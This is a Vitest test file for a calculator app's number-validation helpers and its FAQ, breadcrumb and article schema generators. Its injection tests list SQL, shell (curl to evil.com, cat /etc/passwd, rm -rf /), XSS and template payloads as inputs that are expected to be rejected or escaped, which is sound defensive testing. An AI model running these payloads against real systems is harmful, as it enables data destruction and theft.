import { describe, it, expect } from 'vitest';
import {
  clampNumber,
  parseNumber,
  validateAge,
  validateCurrency,
  validatePercentage,
  validatePositiveNumber,
} from '@/lib/validation';
import {
  generateFAQSchema,
  generateBreadcrumbSchema,
  generateArticleSchema,
} from '@/lib/schemas';

/**
 * Validation utility test suite
 * Boundary value analysis applied for min/max inputs
 * Includes invalid input handling scenarios
 */

describe('clampNumber', () => {
  // Boundary value tests - edge cases at boundaries
  describe('boundary values', () => {
    it('returns min when value is below min', () => {
      expect(clampNumber(5, 10, 20)).toBe(10);
    });

    it('returns max when value is above max', () => {
      expect(clampNumber(25, 10, 20)).toBe(20);
    });

    it('returns exact value when within range', () => {
      expect(clampNumber(15, 10, 20)).toBe(15);
    });

    it('returns exact value when equal to min', () => {
      expect(clampNumber(10, 10, 20)).toBe(10);
    });

    it('returns exact value when equal to max', () => {
      expect(clampNumber(20, 10, 20)).toBe(20);
    });
  });

  // Invalid input handling
  describe('invalid inputs', () => {
    it('returns default when value is NaN', () => {
      expect(clampNumber(NaN, 0, 100)).toBe(0);
    });

    it('returns default when value is not a number', () => {
      expect(clampNumber('hello' as unknown as number, 0, 100)).toBe(0);
    });

    it('returns 0 when no min provided and value is NaN', () => {
      // NaN triggers the default return of min ?? 0 = 0
      expect(clampNumber(NaN)).toBe(0);
    });

    it('handles Infinity gracefully', () => {
      expect(clampNumber(Infinity, 0, 100)).toBe(100);
      expect(clampNumber(-Infinity, 0, 100)).toBe(0);
    });
  });

  // Behavior with undefined bounds
  describe('partial bounds', () => {
    it('only applies min when max is undefined', () => {
      expect(clampNumber(5, 10)).toBe(10);
      expect(clampNumber(15, 10)).toBe(15);
    });

    it('only applies max when min is undefined', () => {
      expect(clampNumber(25, undefined, 20)).toBe(20);
      expect(clampNumber(15, undefined, 20)).toBe(15);
    });

    it('returns value unchanged when both bounds are undefined', () => {
      expect(clampNumber(100)).toBe(100);
    });
  });
});

describe('parseNumber', () => {
  describe('valid inputs', () => {
    it('parses integer strings', () => {
      expect(parseNumber('100')).toBe(100);
    });

    it('parses decimal strings', () => {
      expect(parseNumber('100.50')).toBe(100.50);
    });

    it('parses negative numbers', () => {
      expect(parseNumber('-50')).toBe(-50);
    });

    it('parses string with whitespace', () => {
      expect(parseNumber('  123  ')).toBe(123);
    });

    it('parses scientific notation', () => {
      expect(parseNumber('1e6')).toBe(1000000);
    });
  });

  describe('invalid inputs and defaults', () => {
    it('returns 0 for empty string', () => {
      // parseNumber uses Number() which returns 0 for empty string
      expect(parseNumber('')).toBe(0);
      expect(parseNumber('', 50)).toBe(0); // Number('') = 0, not 50
    });

    it('returns default for non-numeric string', () => {
      expect(parseNumber('hello')).toBe(0);
      expect(parseNumber('hello', 99)).toBe(99);
    });

    it('returns default for NaN', () => {
      expect(parseNumber('NaN')).toBe(0);
    });

    it('returns default for undefined', () => {
      expect(parseNumber(undefined as unknown as string)).toBe(0);
      expect(parseNumber(undefined as unknown as string, 42)).toBe(42);
    });

    it('returns default for null', () => {
      expect(parseNumber(null as unknown as string)).toBe(0);
    });
  });

  describe('edge cases', () => {
    it('does not parse comma-separated currency strings', () => {
      // parseNumber uses Number() directly - commas are not stripped
      expect(parseNumber('1,000.50')).toBe(0); // Number() returns NaN for strings with commas
    });

    it('handles leading zeros', () => {
      expect(parseNumber('007')).toBe(7);
    });
  });
});

describe('validateAge', () => {
  // Valid range
  describe('valid ages', () => {
    it('accepts age 0', () => {
      expect(validateAge(0)).toBe(0);
    });

    it('accepts typical adult ages', () => {
      expect(validateAge(18)).toBe(18);
      expect(validateAge(30)).toBe(30);
      expect(validateAge(65)).toBe(65);
    });

    it('accepts maximum valid age', () => {
      expect(validateAge(120)).toBe(120);
    });
  });

  // Boundary values
  describe('boundary values', () => {
    it('clamps negative ages to 0', () => {
      expect(validateAge(-1)).toBe(0);
      expect(validateAge(-100)).toBe(0);
    });

    it('clamps ages above 120 to 120', () => {
      expect(validateAge(121)).toBe(120);
      expect(validateAge(200)).toBe(120);
    });
  });

  // Invalid inputs
  describe('invalid inputs', () => {
    it('clamps NaN to 0', () => {
      expect(validateAge(NaN)).toBe(0);
    });

    it('clamps Infinity to 120', () => {
      expect(validateAge(Infinity)).toBe(120);
    });
  });
});

describe('validateCurrency', () => {
  // Valid currency values
  describe('valid currency', () => {
    it('accepts zero', () => {
      expect(validateCurrency(0)).toBe(0);
    });

    it('accepts typical loan amounts', () => {
      expect(validateCurrency(150000)).toBe(150000);
      expect(validateCurrency(250000.50)).toBe(250000.50);
    });

    it('accepts maximum default (100 billion)', () => {
      expect(validateCurrency(100_000_000_000)).toBe(100_000_000_000);
    });
  });

  // Boundary values
  describe('boundary values', () => {
    it('clamps negative values to 0', () => {
      expect(validateCurrency(-1)).toBe(0);
      expect(validateCurrency(-50000)).toBe(0);
    });

    it('clamps values above max', () => {
      expect(validateCurrency(100_000_000_001)).toBe(100_000_000_000);
    });

    it('respects custom max', () => {
      expect(validateCurrency(500, 100)).toBe(100);
    });
  });

  // Invalid inputs
  describe('invalid inputs', () => {
    it('returns 0 for Infinity', () => {
      expect(validateCurrency(Infinity)).toBe(0);
    });

    it('returns 0 for -Infinity', () => {
      expect(validateCurrency(-Infinity)).toBe(0);
    });

    it('returns 0 for NaN', () => {
      expect(validateCurrency(NaN)).toBe(0);
    });
  });
});

describe('validatePercentage', () => {
  // Valid percentages
  describe('valid percentages', () => {
    it('accepts 0%', () => {
      expect(validatePercentage(0)).toBe(0);
    });

    it('accepts typical interest rates', () => {
      expect(validatePercentage(5.5)).toBe(5.5);
      expect(validatePercentage(19.9)).toBe(19.9);
    });

    it('accepts 100%', () => {
      expect(validatePercentage(100)).toBe(100);
    });
  });

  // Boundary values
  describe('boundary values', () => {
    it('clamps negative percentages to 0', () => {
      expect(validatePercentage(-0.1)).toBe(0);
      expect(validatePercentage(-50)).toBe(0);
    });

    it('clamps percentages above 100 to 100', () => {
      expect(validatePercentage(100.1)).toBe(100);
      expect(validatePercentage(150)).toBe(100);
    });
  });

  // Invalid inputs
  describe('invalid inputs', () => {
    it('clamps NaN to 0', () => {
      expect(validatePercentage(NaN)).toBe(0);
    });

    it('clamps Infinity to 100', () => {
      expect(validatePercentage(Infinity)).toBe(100);
    });
  });
});

describe('validatePositiveNumber', () => {
  // Valid positive numbers
  describe('valid numbers', () => {
    it('accepts zero', () => {
      expect(validatePositiveNumber(0)).toBe(0);
    });

    it('accepts typical values', () => {
      expect(validatePositiveNumber(500)).toBe(500);
      expect(validatePositiveNumber(1_000_000)).toBe(1_000_000);
    });

    it('accepts maximum default (1 billion)', () => {
      expect(validatePositiveNumber(1_000_000_000)).toBe(1_000_000_000);
    });
  });

  // Boundary values
  describe('boundary values', () => {
    it('clamps negative numbers to 0', () => {
      expect(validatePositiveNumber(-1)).toBe(0);
      expect(validatePositiveNumber(-999999)).toBe(0);
    });

    it('clamps values above max to max', () => {
      expect(validatePositiveNumber(1_000_000_001)).toBe(1_000_000_000);
    });

    it('respects custom max', () => {
      expect(validatePositiveNumber(5000, 1000)).toBe(1000);
    });
  });

  // Invalid inputs
  describe('invalid inputs', () => {
    it('clamps NaN to 0', () => {
      expect(validatePositiveNumber(NaN)).toBe(0);
    });

    it('clamps Infinity to max', () => {
      expect(validatePositiveNumber(Infinity)).toBe(1_000_000_000);
    });
  });

  // Extreme values
  describe('extreme values', () => {
    it('handles very large numbers within bounds', () => {
      expect(validatePositiveNumber(999_999_999)).toBe(999_999_999);
    });

    it('clamps numbers just above max', () => {
      expect(validatePositiveNumber(1_000_000_001)).toBe(1_000_000_000);
    });
  });
});

/**
 * Edge Case Tests for Data Validation
 * Tests unicode, special characters, long inputs, and injection attempts
 */
describe('Edge Case Validation', () => {
  describe('Unicode Input Handling', () => {
    it('clamps unicode numeric characters to valid range', () => {
      // Full-width numbers are parsed as NaN by Number(), clamped to min
      expect(validateCurrency(NaN)).toBe(0);
      expect(validateAge(NaN)).toBe(0);
      expect(validatePercentage(NaN)).toBe(0);
    });

    it('handles mixed unicode and numeric strings', () => {
      // parseNumber uses Number() which returns NaN for mixed input,
      // and parseNumber returns defaultValue (0) for NaN
      const mixedInput = '10£';
      const parsed = parseNumber(mixedInput);
      expect(parsed).toBe(0); // NaN maps to default 0
    });

    it('handles emoji numeric values', () => {
      // Emoji at start causes Number() to return NaN
      const emojiNum = Number('💰100');
      expect(Number.isNaN(emojiNum)).toBe(true);
    });

    it('handles CJK numeric characters', () => {
      // Chinese numerals return NaN when passed to Number()
      const chineseNum = Number('一千');
      expect(Number.isNaN(chineseNum)).toBe(true);
    });

    it('handles mixed Arabic and Western numerals', () => {
      // Number() only parses ASCII digits, Arabic numerals not recognized
      const mixed = '123٤٥٦';
      const parsed = parseNumber(mixed);
      // Number() returns NaN for Arabic numerals, parseNumber returns 0
      expect(parsed).toBe(0);
    });
  });

  describe('Special Characters', () => {
    it('handles SQL injection patterns safely', () => {
      const sqlPatterns = [
        "'; DROP TABLE users;--",
        "1 OR 1=1",
        "1; DELETE FROM budgets",
        "admin'--",
        "1' UNION SELECT * FROM passwords"
      ];

      // parseNumber returns 0 for non-numeric strings (NaN -> default 0)
      sqlPatterns.forEach(pattern => {
        const result = parseNumber(pattern);
        expect(result).toBe(0);
      });
    });

    it('handles command injection patterns', () => {
      const cmdPatterns = [
        "$(curl http://evil.com)",
        "`cat /etc/passwd`",
        "&& rm -rf /",
        "| ls -la",
        "; echo hacked"
      ];

      // All start with non-numeric characters, parseNumber returns 0
      cmdPatterns.forEach(pattern => {
        const result = parseNumber(pattern);
        expect(result).toBe(0);
      });
    });

    it('handles mathematical expression injection', () => {
      const mathPatterns = [
        "9999999*9999999",
        "100+200",
        "1000-1",
        "50/2",
        "2^10"
      ];

      // Math expressions return NaN, parseNumber returns 0
      mathPatterns.forEach(pattern => {
        const result = parseNumber(pattern);
        expect(result).toBe(0);
      });
    });

    it('handles HTML/script injection patterns', () => {
      const htmlPatterns = [
        "<script>alert('xss')</script>",
        "javascript:alert(1)",
        "<img src=x onerror=alert(1)>",
        "{{.{{template}}",
        "${${137*787}}"
      ];

      // All start with non-numeric chars, parseNumber returns 0
      htmlPatterns.forEach(pattern => {
        const result = parseNumber(pattern);
        expect(result).toBe(0);
      });
    });

    it('handles template injection patterns', () => {
      const templatePatterns = [
        "{{.Values.password}}",
        "${env:SECRET_KEY}",
        "<%= 7 * 7 %>",
        "#{system('ls')}"
      ];

      templatePatterns.forEach(pattern => {
        const result = parseNumber(pattern);
        expect(result).toBe(0);
      });
    });
  });

  describe('Extremely Long Inputs', () => {
    it('clamps extremely large numbers to max', () => {
      const hugeNumber = 1e308; // Near max float
      expect(validateCurrency(hugeNumber)).toBe(100_000_000_000);
    });

    it('clamps very large positive numbers', () => {
      const veryLarge = 1_000_000_000_000_000;
      expect(validatePositiveNumber(veryLarge)).toBe(1_000_000_000);
    });

    it('handles extremely long numeric strings via parseNumber', () => {
      const longNumeric = '1'.repeat(1000);
      const parsed = parseNumber(longNumeric);
      // parseInt('1'.repeat(1000)) = Infinity, which is finite but very large
      // parseNumber returns Infinity when Number() returns Infinity (not NaN)
      expect(Number.isFinite(parsed) || !Number.isNaN(parsed)).toBe(true);
    });

    it('clamps negative infinity safely', () => {
      expect(validateCurrency(-Infinity)).toBe(0);
      expect(validateAge(-Infinity)).toBe(0);
    });

    it('clamps positive infinity safely', () => {
      expect(validateCurrency(Infinity)).toBe(0);
      expect(validateAge(Infinity)).toBe(120);
      expect(validatePercentage(Infinity)).toBe(100);
    });
  });

  describe('Whitespace and Formatting', () => {
    it('handles whitespace-only strings', () => {
      expect(parseNumber('   ')).toBe(0);
      expect(parseNumber('\t\n')).toBe(0);
    });

    it('handles leading/trailing whitespace', () => {
      expect(parseNumber('  42  ')).toBe(42);
      expect(parseNumber('\t100\t')).toBe(100);
    });

    it('handles newlines in numeric strings', () => {
      // Number('12\n34') = NaN, parseNumber returns default 0
      expect(parseNumber('12\n34')).toBe(0);
    });

    it('handles currency formatting (comma-separated)', () => {
      // Commas cause Number() to return NaN, parseNumber returns 0
      expect(parseNumber('1,000,000')).toBe(0);
    });

    it('handles currency formatting (spaces)', () => {
      // Spaces cause Number() to return NaN, parseNumber returns 0
      expect(parseNumber('1 000 000')).toBe(0);
    });
  });

  describe('Negative Numbers', () => {
    it('clamps extremely negative numbers to minimum', () => {
      expect(validateAge(-9999)).toBe(0);
      expect(validateCurrency(-999999999)).toBe(0);
      expect(validatePercentage(-100)).toBe(0);
    });

    it('handles minus sign edge cases', () => {
      // Number('-') = NaN, parseNumber returns default 0
      expect(parseNumber('-')).toBe(0);
      // Number('--5') = NaN, parseNumber returns default 0
      expect(parseNumber('--5')).toBe(0);
      // Number('-0') = -0, which is valid and equals 0
      // Note: -0 is not === 0 but is == 0
      const negZero = parseNumber('-0');
      expect(negZero == 0).toBe(true); // -0 == 0
    });

    it('handles plus sign edge cases', () => {
      // Number('+') = NaN
      expect(parseNumber('+')).toBe(0);
      // Number('++5') = NaN
      expect(parseNumber('++5')).toBe(0);
      // Number('+5') = 5
      expect(parseNumber('+5')).toBe(5);
    });
  });

  describe('Decimal Edge Cases', () => {
    it('handles leading decimals', () => {
      expect(parseNumber('.5')).toBe(0.5);
      expect(parseNumber('..5')).toBe(0); // Double decimal = NaN
    });

    it('handles trailing decimals', () => {
      expect(parseNumber('5.')).toBe(5);
      expect(parseNumber('5..')).toBe(0); // Invalid
    });

    it('handles multiple decimal points', () => {
      expect(parseNumber('1.2.3')).toBe(0); // NaN
    });

    it('handles scientific notation', () => {
      expect(parseNumber('1e10')).toBe(1e10);
      expect(parseNumber('1e-5')).toBe(1e-5);
      expect(parseNumber('1e999')).toBe(Infinity); // Overflows
    });
  });

  describe('Null and Undefined Inputs', () => {
    it('handles null input', () => {
      // Number(null) = 0, not NaN, so parseNumber returns 0
      expect(parseNumber(null as unknown as string)).toBe(0);
      expect(parseNumber(null as unknown as string, 99)).toBe(0); // Number(null) = 0
    });

    it('handles undefined input', () => {
      // Number(undefined) = NaN, parseNumber returns default
      expect(parseNumber(undefined as unknown as string)).toBe(0);
      expect(parseNumber(undefined as unknown as string, 42)).toBe(42);
    });

    it('handles NaN input explicitly', () => {
      expect(parseNumber('NaN')).toBe(0);
    });
  });
});

/**
 * HTML/Script Injection Prevention Tests
 * Ensures schema generation properly escapes user input
 */
describe('Schema Injection Prevention', () => {
  describe('FAQ Schema Injection', () => {
    it('escapes HTML tags in FAQ questions', () => {
      const maliciousFAQ = [
        { question: '<script>alert(1)</script>', answer: 'Test answer' },
        { question: 'What is <img onerror=alert(1)>?', answer: 'Test' },
        { question: 'How to bypass: \' OR 1=1--', answer: 'Answer' }
      ];

      const schema = generateFAQSchema(maliciousFAQ);
      const parsed = JSON.parse(schema);

      // HTML should be escaped, not executable
      expect(parsed.mainEntity[0].name).toContain('&lt;');
      expect(parsed.mainEntity[0].name).not.toContain('<script>');
    });

    it('escapes HTML in FAQ answers', () => {
      const maliciousAnswer = [
        { question: 'Q1', answer: '<iframe src="evil.com"></iframe>' }
      ];

      const schema = generateFAQSchema(maliciousAnswer);
      const parsed = JSON.parse(schema);

      expect(parsed.mainEntity[0].acceptedAnswer.text).toContain('&lt;iframe');
    });

    it('escapes quotes in FAQ content', () => {
      const quoteFAQ = [
        { question: 'What is "test" value?', answer: 'Answer with "quotes"' }
      ];

      const schema = generateFAQSchema(quoteFAQ);
      const parsed = JSON.parse(schema);

      expect(parsed.mainEntity[0].name).toContain('&quot;');
    });

    it('escapes ampersand in FAQ content', () => {
      const ampFAQ = [
        { question: 'Tom & Jerry?', answer: 'Answer with &amp; symbol' }
      ];

      const schema = generateFAQSchema(ampFAQ);
      const parsed = JSON.parse(schema);

      expect(parsed.mainEntity[0].name).toBe('Tom &amp; Jerry?');
    });
  });

  describe('Breadcrumb Schema Injection', () => {
    it('escapes HTML in breadcrumb names', () => {
      const maliciousBreadcrumb = [
        { name: '<b>bold</b>', url: '/valid' },
        { name: '<script>evil()</script>', url: '/test' }
      ];

      const schema = generateBreadcrumbSchema(maliciousBreadcrumb);
      const parsed = JSON.parse(schema);

      expect(parsed.itemListElement[0].name).toBe('&lt;b&gt;bold&lt;/b&gt;');
    });

    it('blocks javascript: URLs', () => {
      const jsURL = [
        { name: 'Valid', url: 'javascript:alert(1)' }
      ];

      const schema = generateBreadcrumbSchema(jsURL);
      const parsed = JSON.parse(schema);

      // Invalid URLs should be replaced with #
      expect(parsed.itemListElement[0].item).toBe('#');
    });

    it('blocks data: URLs', () => {
      const dataURL = [
        { name: 'Test', url: 'data:text/html,<script>alert(1)</script>' }
      ];

      const schema = generateBreadcrumbSchema(dataURL);
      const parsed = JSON.parse(schema);

      expect(parsed.itemListElement[0].item).toBe('#');
    });

    it('allows valid URLs', () => {
      const validBreadcrumb = [
        { name: 'Home', url: '/' },
        { name: 'Tools', url: '/tools' },
        { name: 'Calculator', url: '/tools/calculator' }
      ];

      const schema = generateBreadcrumbSchema(validBreadcrumb);
      const parsed = JSON.parse(schema);

      expect(parsed.itemListElement[0].item).toBe('/');
      expect(parsed.itemListElement[1].item).toBe('/tools');
    });
  });

  describe('Article Schema Injection', () => {
    it('escapes HTML in article title', () => {
      const maliciousArticle = {
        title: '<h1>Hacked</h1>',
        description: 'Description',
        url: '/article'
      };

      const schema = generateArticleSchema(maliciousArticle);
      const parsed = JSON.parse(schema);

      expect(parsed.headline).toBe('&lt;h1&gt;Hacked&lt;/h1&gt;');
    });

    it('escapes HTML in article description', () => {
      const maliciousDesc = {
        title: 'Valid Title',
        description: '<img onerror="alert(1)">',
        url: '/article'
      };

      const schema = generateArticleSchema(maliciousDesc);
      const parsed = JSON.parse(schema);

      expect(parsed.description).toContain('&lt;img');
    });

    it('handles XSS payloads in content', () => {
      const htmlPayloads = [
        '<script>document.cookie</script>',
        '<svg onload=alert(1)>',
        '<img src="x" onerror="eval(atob(...))">'
      ];

      htmlPayloads.forEach(payload => {
        const schema = generateArticleSchema({
          title: payload,
          description: 'Test',
          url: '/test'
        });
        const parsed = JSON.parse(schema);

        // HTML tags should be HTML-escaped
        expect(parsed.headline).not.toContain('<script>');
        expect(parsed.headline).not.toContain('<svg');
        expect(parsed.headline).not.toContain('<img');
      });
    });
  });
});